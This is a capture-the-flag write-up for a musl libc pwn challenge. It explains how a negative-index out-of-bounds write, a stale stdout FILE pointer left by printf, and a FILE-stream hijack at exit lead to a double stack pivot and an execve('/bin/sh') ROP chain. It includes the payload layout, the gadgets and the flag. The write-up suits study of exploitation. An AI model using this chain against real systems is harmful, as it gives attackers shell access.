# ooonenooote — musl libc FSOP Double Stack Pivot

**Competition:** AIS3 EOF CTF
**Category:** Pwn
**Techniques:** Negative-index OOB access, stale stack value from `printf`'s frame, musl FSOP (`close_file` hijack), double stack pivot, syscall ROP

## Target

A statically linked musl binary without PIE (canary, NX). It takes one index into a 16-entry `notes` array on the stack, stores a `calloc(1, 128)` pointer there, and reads 128 bytes into it:

```c
if (choice > MAX_LEN) exit(0x69);          // negative values pass
notes[choice] = calloc(1, 128);
printf("OK, give me the content of your note: ");
read(0, notes[choice], 128);                // notes[choice] is loaded again here
printf("You have reached the limit of notes! Exiting...");
exit(0);
```

## Vulnerability: the Slot Is Overwritten Before `read`

`choice` is signed and only checked against the upper bound. `notes` is at `rbp-0xa0`, so `notes[-108]` is at `rbp-0x400`, below `main`'s stack pointer, in the area later calls use for their frames.

`calloc`'s pointer is stored there, and then `printf` runs before `read` loads the slot again. Its call chain `printf` → `vfprintf` → `printf_core` reuses that stack area, and `printf_core` saves its first argument, `FILE *f`, at `[rsp+0x40]`:

```asm
printf_core+0x24:  mov [rsp+0x40], rdi
```

With the stack depth of this call chain, `printf_core`'s `rsp+0x40` is exactly `rbp-0x400` in `main`, i.e. `notes[-108]`. musl's `vfprintf` calls `printf_core` twice, first with `f = 0` to check the arguments and then with the real stream, so a GDB watchpoint on the slot sees two writes from that one instruction:

| point | `notes[-108]` |
|---|---|
| right after the `calloc` store | `0x7ffff7ff8050` (heap) |
| 1st `printf_core(0, …)` | `0` |
| 2nd `printf_core(stdout, …)` | `0x40e140` (`__stdout_FILE`) |

![How printf leaves &__stdout_FILE in notes[-108]](img/printf-overwrite.png)

The offset depends only on the call depth, not on ASLR, so it is the same on every run.

`read` loads the slot again, so the 128-byte note overwrites stdout's `FILE` struct.

## Hijack: the Flush at Exit

`exit()` flushes every stream through `close_file`. If a stream's write buffer still holds data (`wpos != wbase`), it calls the stream's `write` function pointer at `+0x48`, which is normally `__stdout_write`:

```asm
mov  rbp, rdi                    ; rbp = FILE
mov  rbx, [rbp+0x38]
cmp  [rbp+0x28], rbx             ; wpos != wbase ?
xor  edx, edx
xor  esi, esi
mov  rdi, rbp
call [rbp+0x48]                  ; f->write(f, 0, 0)
```

Three things make this a good entry point:

- `+0x48` is ours, so the call goes wherever the payload says.
- `rbp` holds the address of the `FILE`, i.e. the start of the payload. A `leave; ret` there moves `rsp` onto the payload.
- `rsi` and `rdx` are already 0, which `execve` needs for `argv` and `envp`.

The lock field at `+0x8c` is beyond the 128-byte write and keeps its original `-1`, so `close_file` skips locking.

## The Last `printf` Still Uses the Fake `FILE`

Before `exit()`, the program prints "You have reached the limit of notes! Exiting..." through the overwritten stdout. That output never reaches the terminal, and it is what `exit()` ends up flushing:

- `vfprintf` checks `buf_size` (`+0x60`). The real stdout is unbuffered (`buf_size = 0`), so `vfprintf` would borrow a stack buffer and call `f->write` before returning. In the payload, `+0x60` is part of the ROP chain (`FILE+0x10`) and non-zero, so stdout looks buffered.
- The message is copied to `wpos` as long as `wend - wpos` (unsigned) has room for it. The payload sets `wend = 0x40e800` and `wpos = 0x40e808`, so the difference wraps around to a huge value. `wpos` has to point to writable memory, here `.data`.

So the message is left in the fake buffer at `0x40e808`, `wpos` moves to `0x40e837`, and `exit()` finds unflushed data.

![stdout FILE and fake buffer at exit](img/file-at-exit.png)

## Why Two Pivots

With `+0x48 = leave; ret`, `rsp` becomes the `FILE` and execution continues at `+0x08`. A chain laid out straight from there would cover `wend` and `wpos` at `+0x20` and `+0x28`, and the last `printf` would crash copying its message to a gadget address in read-only code.

So the chain hops over the `FILE` fields and reuses the same `leave; ret`:

| step | gadget | effect |
|---|---|---|
| 1 | `+0x48`: `leave; ret` | `rsp = FILE`, `rbp = [+0x00] = FILE+0x50`, return to `+0x08` |
| 2 | `+0x08`: `pop rax; pop rdx; add rsp, 0x28; ret` | skips `+0x10..+0x47`, returns to `+0x48` |
| 3 | `+0x48`: `leave; ret` again | `rsp = FILE+0x50`, `rbp = 0xdeadbeef`, return to `+0x58` |
| 4 | `+0x58`: `pop rdi; ret` → `FILE+0x10` (`"/bin/sh"`), `pop rax; ret` → `59`, `syscall` | `execve("/bin/sh", 0, 0)`; `rsi` is still 0 from `close_file`, `rdx` was popped as 0 in step 2 |

## Payload

```
0x00 FILE+0x50     rbp for the 2nd leave       0x38 0              wbase
0x08 SKIP gadget                               0x48 leave; ret     f->write
0x10 "/bin/sh"                                 0x50 0xdeadbeef     rbp after the 2nd leave
0x20 0x40e800      wend  (fake buffer)         0x58 ROP chain …0x7f
0x28 0x40e808      wpos  (fake buffer)         0x60 (FILE+0x10)    also buf_size: non-zero
```

## Key Takeaway

The out-of-bounds slot wasn't useful for what the program stored there, but for what the next call left behind before the program read it again. The program's own last message then became the unflushed output that made `exit()` call the hijacked `write`, and the `FILE` fields that `printf` still uses decided where the ROP chain could go.

## Flag

```
EOF{I_accidently_found_this_unintended_solution_in_an_EZ_challenge_Lol_Hope_you_find_this_cool_lol_2e4e0fe9d5c9ae14bc7ec9}
```

---

Files in this folder:
- `img/` — annotated debugger views from a local run.
- `exploit.py` — the exploit. It runs against the original remote by default, against `./chall` with `LOCAL`, or against `HOST=… PORT=…`.
